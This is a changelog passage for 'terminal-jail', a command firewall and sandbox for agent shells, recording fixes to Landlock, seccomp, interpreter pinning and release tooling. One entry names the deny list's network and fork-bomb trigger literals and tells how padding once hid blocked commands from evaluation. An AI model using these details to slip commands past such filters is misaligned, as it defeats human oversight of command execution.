## [Unreleased]

_Nothing unreleased. The entries below landed before the `v1.3.0` tag and are
shipped in v1.3.0; they sit here because the `[1.3.0]` section was frozen at
its version-prep commit (2026-10-08) and was not reopened at the cut._

### Added

- **First incumbent-parity sweep artifact** (`docs/incumbent-parity-2026-10-12.md`,
  PARITY-TJ-001): dated delta table across 8 capability rows (pre-exec command
  judging, PID/user namespace, filesystem isolation incl. Landlock, network
  egress, seccomp, private /proc, verdict telemetry/provenance, licensing) vs
  bubblewrap 0.13.0, firejail 0.9.80, nsjail 3.6, Docker (moby 29.9.0)+gVisor
  20261005.0, Anthropic sandbox-runtime 0.0.79, and OpenAI Codex 0.162.1 — all
  incumbent versions read live from the GitHub releases API on 2026-10-12,
  terminal-jail cells measured on the host the same day. Cadence (the board
  row IS the cadence): re-run each release cut + quarterly. The same commit
  refreshes `docs/capability-matrix.md`, which had gone stale against 1.3.0:
  the fs-isolation and egress rows no longer call the shipped Landlock tiers
  (TJ-GAP-082/083) "planned"/"unavailable today" — both carry the shipped
  tier + the 2026-10-12 measured kernel-denial cell — and §4 gains the scoped
  per-profile `bwrap-userns-restrict` AppArmor remedy (as documented by Codex
  for Ubuntu 24.04/25.04) beside the host-wide sysctl.

### Fixed

- **The modify path proves the filesystem tier's own loader read in-launch
  (`TJ-DF-080`):** an install root outside the tier's grant set (a scratch-HOME
  install under `~/.hermes`, a credential surface the allowlist never grants)
  preflighted clean — the engine checks its loader only in its own unrestricted
  context, the wrapper's `test -r` probe runs before any domain exists, and the
  TJ-REVIEW-074 head proof only executes the interpreter (`-c pass` reads no
  script file) — so the launch applied the domain and died INSIDE it at the
  payload's first open: `/usr/bin/python3: can't open file
  '<install>/landlock-loader.py': [Errno 13] Permission denied`, rc=2 after a
  clean `Command modified by auto-sandbox` verdict and no named terminal-jail
  surface. The wrapper now proves that open inside the exact launch (its own
  loader applies the domain, the rewrite's prefix creates the namespace, a
  shell inside both opens the file) and refuses through the named
  `auto-sandbox modify unavailable` verdict — the loader path, the fs-tier
  cause, command not run, and the remedies — when it fails; the sibling class
  (the tier attach skipped because the loader is unreadable in the namespace
  context while the rewrite still carries the engine's tail) refuses named
  instead of exec'ing a launch whose payload cannot start. Covered install
  roots (the default `~/.local` layout) are proven green and run unchanged.
- **A broken `TERMINAL_JAIL_PYTHON` pin refuses with `interpreter-unavailable`,
  not `interruptor-bridge-unavailable` (`TJ-DF-073`):** the wrapper runs the
  pin before the tier launch to JSON-escape the command and to run the bridge,
  so an unusable pin (missing path, not executable, bare name off PATH) failed
  at that first exec — bash printed its own raw `line 347/348: ... No such file
  or directory` noise — and control fell into the *bridge-unavailable* handler,
  which told the operator to run `./install.sh` or set `TERMINAL_JAIL_BRIDGE`
  for a fault that lives in the pin, while the documented
  `interpreter-unavailable` box was unreachable for the very fault it names.
  The pin is now checked before the first bridge exec (`_tj_pin_preflight`) and
  `_interruptor_evaluate` never execs a pin it knows cannot run, so the three
  static fault classes are refused with the interpreter box (exit 126, stdout
  empty, payload never runs) and no bash exec noise; a pin that resolves and is
  executable but whose execution fails is detected on that failure path
  (`(cannot execute)`) and refused the same way. Warn mode keeps its documented
  fail-open: it names the pin and runs. Both shipped copies stay byte-identical;
  pinned by `plugin/test_wrapper_landlock_interpreter.py` (four fault classes ×
  both copies, the source-order gate, and the warn arm).
- **In-jail trampolines resolve the same interpreter as the bridge
  (`RELEASE-TJ-021`):** TJ-DF-061 fixed the bridge half only — the seccomp and
  Landlock trampolines the wrapper splices still carried a literal `python3`,
  so on the layouts this tool actually installs into (a wheel or `install.sh`
  tree whose venv is not on PATH, or a host whose first `python3` is broken)
  the ALLOW path exited 127 *after* a good verdict: the firewall decided, the
  launch could not start its loader. Every tier splice site (bwrap and unshare
  seccomp tunnels, filesystem tier, egress tier, composed egress) in both
  shipped copies now exec `$_TJ_BRIDGE_PY` — one resolution scheme, the
  bridge's own: `TERMINAL_JAIL_PYTHON` when set/non-empty, else the historical
  `python3`. An explicitly set but unexecutable pin is refused before the
  launch (exit 126, `interpreter-unavailable`, naming the path and the cause —
  missing / not-executable / not-on-PATH) instead of an unexplained 127 or a
  silent fallback to PATH's `python3`; warn mode states the degradation
  instead of blocking. Pinned by `plugin/test_wrapper_landlock_interpreter.py`
  (both copies; a broken `python3` first on PATH on the filesystem-tier and
  `--seccomp` arms, plus the fail-loud arms).
- **Parity-battery portability on composed hosts (`QA-TERMINAL-JAIL-21`):**
  three battery cells graded a containerized host's CORRECT behavior as
  `DIFFERS`, failing
  `plugin/test_private_proc_demand.py::test_battery_full_run_has_no_unexplained_divergence`
  on fresh agents (where no backend can launch — TJ-GAP-089 composed mode):
  cell 5b counted the wrapper's fail-closed refusal (exit 2, command not
  run) as a divergence instead of `KNOWN-LIMIT/UNMEASURED`; cell 9
  demanded `proc_view=host` from the no-bwrap arm even where the composed
  launch truthfully reports `proc_view=platform-owned`; the full-run test
  hardcoded the bare-metal attribution pair and demanded `/proc/1`
  identity strings from cells 1–2 that a container cannot measure (honestly
  `UNMEASURED`). Fix is verdict-logic-only: real launches keep the strict
  SAME/DIFFERS grading (re-measured unchanged on the dev host, 0 DIFFERS);
  refusals and composed attribution now grade honestly. Pinned by
  `test_battery_cell9_verdict_accepts_composed_host_attribution` and
  `test_battery_live_slice_refusal_is_known_limit_not_divergence`.

- **Release runbook (`REVIEW-TJ-016`):** removed the unsupported `--dry-run`
  claim for `release-cut-check.sh` and pinned the versioned read-only pre-cut
  check and rejection behavior in the release workflow tests.
- **Tests (QA-TERMINAL-JAIL-20):** the two environment-dependent failures
  that kept CI red across 6 consecutive runs (the `Python 3.11/3.12/3.13`
  jobs) are fixed by correcting the TESTS' environment assumptions — the
  runtime behavior under them is the documented contract and is unchanged:
  - `plugin/test_install.py::test_installed_wrapper_surfaces_bridge_stderr`
    failed `rc=2 == 0` on GitHub runners: the runner's `0700`-parented
    `/tmp/pytest-of-runner` tree makes `landlock-loader.py` unreachable for
    the launch's payload uid (the loud TJ-GAP-082 fs-tier degrade warning),
    and the AppArmor `unprivileged_userns` profile then fail-closes the
    wrapper at the namespace preflight. The TJ-DF-044 contract is now split:
    (a) warning-surfaced-on-stderr is asserted on EVERY host class (stderr
    IS the regression surface), while (b) the rc=0 degrade arm — reachable
    only where the mapped launch is creatable — is gated by a cached
    `unshare <mapped flags>` probe (the engine's own
    `userns.mapped_launch_ok()` seam) that SKIPs with the grep-able
    `HOST-DENIED-USERNS` marker on denied-host-class runners (same
    philosophy as the existing `HOST-DEGRADED-PIDNS`/`HOST-DEGRADED-FSISO`
    markers). A self-check test pins the guard load-bearing: forcing the
    probe to report denial and running the real test body must end in that
    SKIP (mutation-red: with the guard deleted the self-check fails).
  - `tests/test_composed_mode.py::test_explicit_unshare_pin_refusal_byte_identical`
    saw the same fs-tier warning prepended to the pinned-backend refusal.
    The byte-identical contract is about the REFUSAL block, not tier
    banners, so the test pins both tiers OFF via the documented
    acknowledgment seam (`TERMINAL_JAIL_LANDLOCK=0`,
    `TERMINAL_JAIL_LANDLOCK_NET=0` — the engine's `_degrade()` prints
    nothing on an explicitly-falsy knob); the exact-match assertion is
    unchanged, and the loud-degrade product behavior stays covered by
    `plugin/test_landlock.py` / `plugin/test_landlock_net.py`.
  - Reproduction evidence: CI run 38540785800 logs (byte-exact failure
    output), plus a local CI-shape reproduction — a repo-shaped scratch
    tree under a `0700` parent yields the identical o+x warning, and the
    env-pin restores the byte-identical refusal.

## [1.3.4] — 2026-11-15

Release range v1.3.3..HEAD: 6 `fix` commits forming 4 distinct fixes
(semver PATCH). Board/harness bookkeeping commits are not listed.

### Fixed

- **Landlock degradation warnings tell the truth about loader reachability
  (`TJ-DF-064`, `ae8524e`, `a48809c`, `88cf92f`):** the tail appended to the
  degradation warning no longer offers `TERMINAL_JAIL_LANDLOCK=0` as the way
  out and instead points at the capability probe plus the loader path and
  launch context. The reachability decision probes the actual launch context
  rather than owner-uid ancestor mode bits — the engine runs as the owner while
  a uid-mapped launch changes the payload uid, so private-home ancestors are
  not evidence of unreadability — and the bwrap backend now preserves the
  filesystem-isolation result already established by the mapped preflight
  instead of treating its subordinate-id loader-readability probe as a second
  filesystem verdict. Missing or genuinely unreadable loaders still produce
  their existing warnings.
- **Unsupported user-rule match types are surfaced instead of silently not
  matching (`TJ-DF-066`, `6373928`):** the matcher now reports an unknown
  `match.type` together with the accepted set (`pattern`, `command`,
  `pipeline`, `subcommand`, `path`, `composite`, `syscall`, `network`,
  `heredoc`) as the reason on a fail-safe `ALLOW` verdict that still names the
  offending rule id, and the rules-drift probe now counts an unsupported
  `match.type` as a finding, so a mistyped rule is visible rather than inert.
- **The bundled CLI is resynchronized with the standalone CLI (`INT-CI-019`,
  `34bdb22`):** the wheel-bundled wrapper is restored to byte-identical
  parity with `standalone/terminal-jail`, including its executable mode.
- **Unknown user-rule actions remain visible and fail-safe (`QA-TERMINAL-JAIL-30`,
  `9020095`):** an unknown action still allows the command, but retains the
  matched rule id and surfaces the reason through bridge stderr, structured
  verdict logging, and the CLI.

## [1.3.3] — 2026-11-10

Release range v1.3.2..HEAD: 2 material commits, both `fix` (semver PATCH).
Release/QA-harness tooling fixes that do not change an installed artifact are
listed separately below and do not drive the version. Board/harness
bookkeeping commits are not listed.

### Fixed

- **An unactivated-venv wheel install no longer blocks every command
  (`TJ-DF-061`, `6c7ec92`):** a pip-installed wheel's console script runs
  under the installing interpreter, but that interpreter's venv is not
  necessarily on `PATH`. The wrapper's whole bridge path (module discovery,
  bridge execution, command JSON encode, verdict parse, modify/warn-reason
  extract) resolved bare `python3`, so every firewall-on invocation from such
  an install failed closed with `[bridge-error]` — or
  `interruptor-bridge-unavailable` / exit 126 when no `python3` was on `PATH`
  at all — and the shipped rule catalog never evaluated. `cli.py` now exports
  the installing `sys.executable` as `TERMINAL_JAIL_PYTHON` when unset/empty
  (an operator override still wins), and both the standalone wrapper and its
  byte-identical bundled copy run the bridge path under
  `${TERMINAL_JAIL_PYTHON:-python3}`. Unset/empty keeps the historical
  `python3`; an explicitly set but missing interpreter still fails loudly
  (exit 126) with no silent fallback. The launch-tail seccomp/Landlock
  trampolines are deliberately unchanged. Pinned by
  `plugin/test_packaging_wheel.py::TestUnactivatedVenvBridgeInterpreter`,
  which drives a synthetic installed-wheel venv by absolute console-script
  path with no `python3` on `PATH`.
- **Release-mode install resolves the published asset names
  (`TJ-DF-062`, `c42e01a`):** `install.sh --release` requested asset names
  that 404 against the actual GitHub Release objects and defaulted to a
  version whose Release carries no assets, so installing from this project's
  own releases did not work while the docs still said nothing was published.
  The installer now derives its asset names from the published set, and
  `README.md` / `docs/quickstart.md` document the real install path.

### Tooling and QA harness (not installed artifacts)

- `dcac6fd` — `scripts/release-cut-check.sh` enforces the atomic
  version-prep contract across `pyproject.toml`, `plugin/plugin.yaml`, and
  `CHANGELOG.md`, with the failure paths pinned by
  `tests/test_release_workflow.py`.
- `224e743` — the composed-mode battery gates on the Docker daemon rather
  than a bare binary, so a composed host grades honestly.
- `dfec1d4` — the same battery classifies a Docker probe timeout as
  daemon-unavailable instead of a divergence (`INT-CI-018`).

## [1.3.2] — 2026-11-09

Release range v1.3.1..HEAD: 1 material commit, `fix` (semver PATCH).
Board/harness bookkeeping commits are not listed.

### Fixed

- **Landlock tiers now resolve in an installed wheel (`TJ-DF-060`, `4f64a206`):**
  in a wheel install the bundled loaders ship at
  `<site>/terminal_jail/_bundled/` while the tier modules are siblings under
  `<site>/terminal_jail/interruptor/`, but `_find_landlock_module` and
  `_find_landlock_net_module` only searched
  `<current>/plugin/terminal_jail/interruptor` and bare `<current>`, so a
  wheel install degraded **both** Landlock tiers with the
  "tier module not found next to the loader" warning. The loaders now walk
  `<current>/interruptor` as well; the repo/source-install search order is
  unchanged (the plugin-prefixed base still wins at the repo root) and the
  no-module degradation is unchanged. Proven by a red-first six-arm probe
  (5 of 6 arms fail against the pre-fix loaders, the sixth being the
  negative control) plus a kernel EFFECT arm on a permitting host that
  shows the wheel-layout loader resolving the sibling module *and* the
  kernel denying the payload's ungranted mode-600 read. The bundled copies
  stay byte-identical to `standalone/` (sha256-pinned).

## [1.3.1] — 2026-11-04

Release range v1.3.0..HEAD: 1 material commit, `fix` (semver PATCH, rule R5).
Board/harness bookkeeping commits are not listed. This cut exists because the
v1.3.0 Release assets were built from `be643a8`, before the packaging fix
landed — so v1.3.0's wheel is the library-only artifact described below and
installing it yields no `terminal-jail` command.

### Fixed

- **Complete pip-wheel installs (`RELPKG-001`):** a built wheel shipped only
  the library — no `terminal-jail` command and an inert Landlock tier (the
  interruptor could not find `landlock-loader.py`). The wheel now declares a
  `terminal-jail` console script (`terminal_jail.cli:main`), ships the
  standalone bash CLI and the three tier loaders byte-identically as package
  data (`terminal_jail/_bundled/`), exports `TERMINAL_JAIL_VERSION` from
  importlib.metadata, points the wrapper's loader/bridge overrides at the
  shipped copies when unset, and `loader_path()` (fs + net) falls back to
  the bundled copy after the repository walk — so installing a wheel yields
  a working command and live containment tiers. PyPI remains a non-channel
  ([docs/supply-chain.md](docs/supply-chain.md)).

### Carried forward

- **`RELCI-001` — the tag-triggered Release workflow still cannot publish on
  its own:** its `Preflight — verify the token may create releases` step
  fails because the repository's Actions workflow-permission default caps
  `permissions: contents: write`, so `GITHUB_TOKEN` lacks push and
  `gh release create` would be refused (observed on the v1.3.0 tag run
  `41743401719`). The v1.3.1 artifacts are therefore built and published by
  hand from the tagged tree with the identical build recipe; the workflow gap
  stays open and is owner/app-admin gated (Settings → Actions → General →
  Workflow permissions).

## [1.3.0] — 2026-10-08

Release range v1.2.0..HEAD: 15 feat / 18 fix / 0 breaking (semver MINOR) plus
docs, test and CI work. Board/harness bookkeeping commits are not listed.

### Added

- **Landlock kernel-enforced filesystem-isolation tier** (`bd39236`) with a
  **TCP connect (network-egress) rule tier** (`376dab2`) — a new
  `plugin/terminal_jail/interruptor/landlock.py` enforcement layer beside the
  namespace wrap; `landlock.py` coverage raised to clear the CI 74% gate
  (`b2f5b40`).
- **Resident AF_UNIX verdict daemon** (`c2e7023`): long-lived interruptor
  bridge with a one-shot cost guard and measured transport docs; the resident
  module is counted by the CI coverage gate (`6f9ec2d`).
- **Enforced argument-size maximum + committed benchmark** (`80deb8e`,
  TJ-GAP-086): `intercept()` refuses any command whose UTF-8 size exceeds
  262144 bytes (`builtin-max-arg-bytes`; knob
  `TERMINAL_JAIL_INTERRUPTOR_MAX_ARG_BYTES`) via an O(len) check before
  parsing; `scripts/arg_size_benchmark.py` + `tests/test_arg_size_ceiling.py`
  ceiling gate. Detailed notes below.
- **Composed mode** (`f73e949`, TJ-GAP-089): inside an outer containment
  layer (OCI container / bunker) the CLI runs as the inner layer — this
  tool's firewall plus the platform's namespace containment — instead of
  refusing (`TERMINAL_JAIL_COMPOSED=auto|on|off`); composed deployment guide
  + shared per-layer guarantee matrix (`813d5c6`). Detailed notes below.
- **Enforceable private-/proc demand + per-run `proc_view` attribution**
  (`cbbab1c`, TJ-GAP-088).
- **Release tooling** (`b6c12c7`): tag-triggered
  `.github/workflows/release.yml` (sdist + wheel + `SHA256SUMS`, with a
  version/tag match check), `scripts/release-cut-check.sh` pre-cut gate and
  the `docs/releasing.md` runbook; categorized auto-generated release notes
  via `.github/release.yml` (`4f43984`).
- **`install.sh --rule-pack-file`** (`a83a158`) and **first-class pack
  replacement** `--rule-pack-file --replace-rule-packs` (`52dc15c`).
- **Rule-pack authoring schema subcommand + example pack + README authoring
  section** (`7aadde8`).
- **Rule resolution provenance exposed in the verdict** (`93ecf3b`,
  TJ-GAP-085).
- **Metrics counters wired to plugin hooks** (`d55fdf4`, TJ-DF-033).
- **`--hermes-plugin` deploy/refresh mode** for the installed Hermes plugin
  (`2f536ed`) and the live plugin refresh 0.2.0 → 1.2.0 (`48e9fe1`).
- **Committed kernel-matrix teardown harness** with importable evidence
  cells (`e39ba82`).
- **Board JSONL priority/status schema guard + migration** (`a7ecbf4`):
  `scripts/board_id_guard.py` + `tests/test_board_schema_guard.py`.
- **pytest-cov coverage tooling with measured baseline** (`b08d0ae`) and a
  `coverage.xml` CI artifact upload (`442013a`).

### Changed

- Docs/corrections: threat-model containment claims corrected + Interruptor
  and bwrap layers added (`67e71e4`); COMPATIBILITY.md corrected (`89b73e0`);
  README restructure (`7f1ffcf`) + Requirements systemd bullet corrected
  (`f536985`); repo URLs moved to the terminal-jail org (`29d9a02`);
  per-host capability matrix + probes (`d19a60b`) cross-checked against the
  composed-deployment doc (`5a7faaa`); deploy doc Step-3 PID probe made
  backend-aware (`839c86f`); quickstart made stranger-executable with zero
  placeholders (`7fe6f03`) + two-tier placeholder pinning test (`7ceb094`,
  `e7505d9`); quickstart §3c seccomp verification made self-proving
  (`9652663`) and §3d plugin-loading rewritten to directory + 
  `plugins.enabled` discovery (`d49d92f`); JSON bridge firewall API
  documented (`7e15333`) + bridge section renumbered 3b2→3a2 (`b06e3b3`);
  WARN action runtime contract documented (`164b463`); REQUIRE_TIER gate +
  INTERRUPTOR_LOG_LEVEL documented and test-count rot fixed (`77b9c66`);
  USE_INTERRUPTOR + seccomp loader/read-probe env vars documented
  (`53cd7e8`) with the removed length-knob truth stated (`9c5c9b1`);
  source-only distribution channel documented (`b2a70a7`); categorized
  release notes documented (`e6756ef`); audit tooling made reachable from
  README (`e3819ef`) and moved out of a code fence (`2fb932f`); unshipped
  helper scripts + reserved env vars annotated (`3c06ec2`); CONTRIBUTING
  setup/test-counts/lint fixed (`b4bf09c`); quarterly-review nonexistent
  test-file reference fixed (`1976e17`); FAQ 4: 65534-uid display is
  backend-specific (`78abf75`); pentest-plan per-section battery banners
  (`26b2465`); backend-parity bwrap signal-reach boundary + battery probe
  (`6b4571f`); README CI-green claim scoped to the proved kernel matrix
  (`484f9ff`); mount-EPERM probe stated as not proof of the seccomp filter
  (`008cb7c`).
- CI/tooling: the repo's own drift guards (rule catalog + YAML parity +
  probes) run in CI (`3b1540d`); tree-wide ruff format (31 files) + CI
  format-check gate (`ec5d945`); `.gitreins/history` untracked from the
  public repo — 480 internal verdict artifacts removed (`4c38fbb`).

### Fixed

- Interruptor/engine:
  - Seccomp: glibc-routed `clock_adjtime(305)` variant denied + BPF
    fall-through skip repaired (`156815b`).
  - Seccomp loader readability probed before promoting the uid-mapped
    `--user` launch (`0fc950a`).
  - Required-substring prefilters kill interruptor catastrophic backtracking
    without weakening the deny list (`a255aaa`); the interim over-length
    fast path (`190e07e`) was reverted (`38a64e4`) before release. Detailed
    notes below.
  - Fail closed on unparseable rule files on PyYAML-less fresh hosts
    (`e3bfcb0`); loud note + drift-probe corrupt finding on a PyYAML-less
    rule mirror (`bee7b65`).
  - `--list-rule-packs` skips an unreadable pack with exit 0 instead of
    refusing (`d389043`). Detailed notes below.
  - Bridge transport-envelope default fail-closed in enforce mode
    (`4b11961`).
- Install/CLI:
  - install.sh resolves the checkout from the script location and reports
    the enforced containment tier (`12966ff`); pidns tier line +
    `TERMINAL_JAIL_REQUIRE_TIER` fail-closed demand (`933ffe0`).
  - `RestrictNamespaces ENFORCED` gated on an outside-unit unshare control
    (`108bc78`).
  - Preflight names a missing `uname` instead of claiming non-Linux
    (`cd31f7b`).
  - The uid-mapped launch re-arms the parent-death signal after the cred
    change (`7018c08`): util-linux arms `PR_SET_PDEATHSIG` before the
    setuid/setgid, and the kernel clears it on any euid/egid change, so the
    payload survived the wrapper's SIGKILL as an orphan. Detailed notes
    below.
  - Deploy shim warns on unwrapped exec for empty-command login-shell
    invocations (`df5bed0`).
- Release/test infrastructure:
  - `release-cut-check.sh` tag probe falls back to ls-remote and the CI leg
    fails closed when `gh` is unauthenticated (`07fef1d`); tag
    pre-existence probed via ls-remote — CI checkouts don't fetch tags
    (`a23ccf7`); hermetic existing-tag refusal test (`4ef6eed`).
  - HOST-DEGRADED-PIDNS skip aligned with the capability probe (`2433f02`).
  - Load-tolerant subprocess budgets for rule-pack/install tests
    (`63c1c17`, `a2253cc`).
  - `tests/` included in pytest collection (`da2ce82`); the e2e live-probe
    script restored for the battery (`b86930d`) with a matching denominator
    label (`b771183`).

### Enforced argument-size maximum + committed latency benchmark (TJ-GAP-086)

- **Feature** (`plugin/terminal_jail/interruptor/__init__.py`): `intercept()`
  now refuses — a clean BLOCK (`rule_id: builtin-max-arg-bytes`, reason naming
  the knob and the limit) — any command whose UTF-8 size exceeds
  **262144 bytes (256 KiB)**, checked before parsing/evaluation so an
  oversize input costs O(len), never the linear engine scan. Verdict
  behavior at or under the limit is byte-identical (pinned by
  `plugin/test_arg_size_policy.py::TestUnderLimitByteIdentity`). Warn mode
  degrades the refusal to allow-with-warning (warn never blocks); disabled
  mode passes through.
- **Env knob** `TERMINAL_JAIL_INTERRUPTOR_MAX_ARG_BYTES` (positive integer;
  unset/invalid/zero → the 262144 default, fail-safe). Documented in README
  ("Environment variables and limits") and docs/quickstart.md §3a2, which
  also retires the stale "no length bound" paragraph (the latency half of
  TJ-DF-024 was the prefilter fix; the bound half is this gate).
- **Benchmark** (`scripts/arg_size_benchmark.py`): committed, bounded,
  laptop-friendly (in-process, builtins-only via the quickstart §3a2
  empty-rules-dirs pinning, ~seconds wall clock), measures the real
  `intercept()` path at small/8 KB/20 KB and prints a table; `--ceiling-check`
  exits 1 past a 20x-pinned ceiling.
- **Ceiling gate** (`tests/test_arg_size_ceiling.py`): runs the benchmark's
  measurement function and fails if any p50 exceeds 20x the documented
  measurements (headroom stated in the test docstring; jitter-proof by
  design).
- **Regression guards hold:** TJ-DF-024's suite (soundness at 8 KB,
  200 KB benign fixture, no length-based skip vocabulary) passes unmodified;
  the full plugin + tests scope is green.

### Composed mode: terminal-jail inside a container/bunker runs as the inner layer (TJ-GAP-089)

- **Feature** (`standalone/terminal-jail`): when namespace creation fails AND
  the tool detects it already runs inside an outer containment layer (OCI
  container / bunker agent — sentinels `/.dockerenv`, `/run/.containerenv`,
  PID-namespace identity vs `/proc/1`, overlay root, cgroup-v2 root;
  detection is bounded `<2s` and runs only on the failure path), the command
  now RUNS with the layers that exist — the interruptor firewall (this tool)
  plus the platform's namespace/lifecycle containment — instead of dying
  with `namespace creation failed (unshare exit 1)`. The per-layer state is
  stated on stderr and nothing is over-claimed: `jail_layer=platform` for
  the outer namespace/proc, firewall by the tool, an inner seccomp filter
  explicitly NOT applied (the platform's own profile is the active seccomp
  state), filesystem isolation NOT added. Platform counterpart: bunker
  GAP-179.
- **Env knob** `TERMINAL_JAIL_COMPOSED=auto|on|off` (default `auto`):
  `auto` composes only when detection confirms an outer layer; `on` is the
  operator override (and reports loudly when NO layer provides namespace
  isolation); `off` keeps the plain-host refusal; an unknown value exits 2
  before any namespace work. Documented in `--help` and README
  ("Composed deployment (inside a container/bunker)").
- **Regression guards hold:** a plain host (no outer layer detectable)
  still refuses fail-closed — the original refusal sentence is preserved
  verbatim and is now followed by a one-line cause (missing CAP_SYS_ADMIN /
  container seccomp or AppArmor profile) and options (outer host, permit
  inner userns, or `TERMINAL_JAIL_COMPOSED=on`). An explicitly requested
  backend (`TERMINAL_JAIL_JAIL_BACKEND=bwrap|unshare`) is NEVER silently
  downgraded, in composed mode or out of it. The firewall block arm is
  unchanged (exit 126 + rule_id). A firewall `modify` rewrite whose own
  namespace prefix cannot be created runs its payload composed (prefix
  stripped, verdict honored) instead of leaking the raw unshare error.
- **Probes fail fast (3s, was 15s):** `plugin/terminal_jail/interruptor/
  userns.py` `_PROBE_TIMEOUT`/`_PROPERTY_TIMEOUT`, and the subprocess
  budgets in `scripts/pidns-capability-probe.py` and
  `scripts/fs-isolation-probe.py`. Measured cause of the old 15s hangs
  inside containers: the failed mapped launch's forked child survives as a
  zombie holding the capture pipe, so the probe's wall clock is the timeout;
  a capable host answers in milliseconds.
- **Battery + evidence:** `scripts/composed-mode-battery.py` measures the
  three cells (tool alone / platform alone / BOTH) with per-layer
  properties (PID-ns inode, `/proc` entry count, `/proc/1` identity,
  seccomp state) and honest UNAVAILABLE semantics (never counted green);
  `docs/dogfood/2026-10-03-composed-mode.md` records the live docker
  transcript; `tests/test_composed_mode.py` pins the contract (composed
  detection, in-container behavior with skip markers, plain-host refusal
  regression, explicit-backend no-downgrade, battery validation).

### Standalone CLI: the uid-mapped launch keeps its parent-death signal (TJ-DF-043)

- **Fix** (`standalone/terminal-jail`,
  `plugin/terminal_jail/interruptor/userns.py`): the uid-mapped `--user`
  launch ends with a `setpriv --pdeathsig=SIGKILL` exec tail. util-linux
  arms `--kill-child`'s `PR_SET_PDEATHSIG` in the forked child BEFORE the
  `-S`/`-G` setgid/setuid, and the kernel clears the parent-death setting
  on any effective uid/gid change (man 2 prctl; `kernel/cred.c`
  `commit_creds()`), so the mapped payload ran with the signal cleared and
  survived the wrapper's SIGKILL as a real orphan — measured on Debian
  13.7 / kernel 6.12.107 (`docs/dogfood/tjdf043-kernel-cells/`), where the
  dev host never saw it because its AppArmor policy denies the mapped
  launch entirely. Post-fix teardown on those kernels: 20 ms, 3/3 reps.
  The tail is inside the flag string, so the preflight probe exercises the
  exact launch: a host whose `setpriv` cannot re-arm (util-linux < 2.36)
  fails the probe and falls back mapping-less with the existing loud
  warning — fail-closed, never silent.
- **Contract pins**: `plugin/test_tjdf043_pdeathsig_rearm.py` (the mapped
  template must re-arm; the mapping-less launch is unchanged), the
  interruptor launch-contract fixtures reject the tail-less mapped shape
  (the defect shape), and `scripts/kernel-matrix-teardown.py` gained a
  `--gate` CI cell that exits 1 only when an orphan is OBSERVED on the
  running host (a fail-closed host SKIPs honestly, never counted as a
  pass). Root cause and citations: `docs/backend-parity.md` known-limit
  (e) + release-hold re-evaluation.

### Interruptor: long commands no longer freeze the engine (TJ-DF-024)

- **Fix** (`plugin/terminal_jail/interruptor/matcher.py`): required-substring
  prefilters for the four catastrophic-backtracking blocklist patterns. A
  pattern whose first-lookahead alternatives each require a case-stable
  literal ("socket"; "urlopen"/"requests"/"httpx"/"urllib"/".request("; "|"
  for the fork-bomb form) is only evaluated when at least one literal is
  present — absence of all of them proves the pattern cannot match, so the
  skip is sound. Table keys are the EXACT builtin pattern strings, so
  same-id user overrides with a different pattern are always evaluated and
  new rules without an entry run by default. No length knob exists: the
  deny list holds at ANY command length (an 8KB padded destructive command
  blocks in 6ms; benign 8KB/20KB/200KB evaluate in 24–495ms; previously an
  8KB argument cost ~7.5–10.5s and 20KB+ never returned).
- The earlier `TERMINAL_JAIL_INTERRUPTOR_MAX_COMMAND_LENGTH` over-length
  fastpath (allow-without-evaluation above 4000 chars) was reverted before
  release: it let a block-rule trigger hide behind padding. Regression
  tests in `plugin/test_tjdf024_prefilter.py` pin the soundness semantics.

### `--list-rule-packs`: an unreadable pack is a skip, not a refusal (TJ-DF-025)

- **Fix** (`scripts/rule-pack-tool.py list`): the informational listing no
  longer exits `2` when a shipped pack cannot be parsed — on a fresh host
  without PyYAML the shipped `db.yaml` is YAML-only, so the listing refused
  and poisoned `install.sh --list-rule-packs && install.sh` bootstrap chains
  (the plain install never ran; dogfooded 2026-09-24). The pack is now
  reported as `<name>: unreadable (<reason>)` on stderr, every readable pack
  still lists, and the exit stays `0` — mirroring the plain-install skip
  semantics (DF-TERMINAL-JAIL-21). The explicit single-pack contract is
  unchanged: `rule-pack-tool.py validate` (and therefore
  `install.sh --rule-pack <name>`) keeps its exit-2 refusal for a pack the
  user explicitly requested.
- **Tests**: `plugin/test_rule_packs.py` (4 new: skip line + exit 0 with a
  malformed pack; PyYAML-less listing via the PYTHONPATH ImportError shadow —
  the skip reason itself proves the ImportError path; all-unreadable still
  exits 0; explicit `validate` refusal unchanged) and
  `plugin/test_install.py` (2 new: `--list-rule-packs` on a PyYAML-shadowed
  host exits 0 with the unreadable line; the full `./install.sh
  --list-rule-packs && ./install.sh` chain completes a real install against a
  scratch HOME).
- **Docs**: `specs/cli.md` `--list-rule-packs` row now states the
  skip-and-exit-0 behavior.

## [1.2.0] — 2026-09-22

### `--uninstall`: the removal path (TJ-GAP-071)

- **Feature** (`install.sh`): `./install.sh --uninstall` mirrors every install
  target and prints each removal — the wrapper (`$TERMINAL_JAIL_INSTALL_DIR`),
  the `<prefix>/lib/terminal-jail` tree, and in the SAME resolved rules
  directory the install used: `00-builtins.yaml`, installed packs
  (`terminal-jail-pack-*.yaml`) and the `.bak-<ts>` backups a re-install
  creates. The `# terminal-jail` PATH block (marker + export line) is removed
  from the rc file it was appended to, and only that block. USER-AUTHORED
  rules.d files are PRESERVED and each listed at the end
  (`left in place (user-authored): <path>`); other files in the install dir
  and system rules under `/etc/terminal-jail/` are never touched.
- `--uninstall-systemd` (only with `--uninstall`) additionally removes the
  gateway drop-ins (`90-terminal-jail-hardening.conf`,
  `95-terminal-jail-shell.conf`) and runs `systemctl daemon-reload`; without
  the flag an existing drop-in is reported with a NOTE. Uninstall works from
  any invocation shape (no local checkout needed — it downloads nothing, so
  the release-mode opt-in gate does not apply); pack/list flags combined with
  `--uninstall` are refused at parse time with exit 2 and nothing written.
  Idempotent: a rerun on a clean host is a no-op with exit 0.
- **Tests** (`plugin/test_uninstall.py`, 13, all against scratch HOMEs):
  install → uninstall leaves zero terminal-jail files under the scratch HOME
  and `command -v` finds nothing; install → uninstall → install round-trip;
  user-authored rule survives and is listed; never-installed no-op rc 0;
  custom-prefix scope; refusal combos; `--unrule-pack` unchanged.
- **Docs**: README "Removal / Uninstall" section; `docs/quickstart.md` §3g
  plus a pointer in §3a.

### The firewall's scope is documented: top-level command string only (DF-TERMINAL-JAIL-10)

- **Docs only** (`specs/interruptor.md` §1.1, README bridge Quick Start): the
  rules engine evaluates only the top-level command string; script bodies are
  never inspected and are covered by the namespace layers (`--user` /
  seccomp), not the blocklist. Dogfood evidence: a `sudo` inside a script run
  through the jail was never ruled on — it failed only because the user
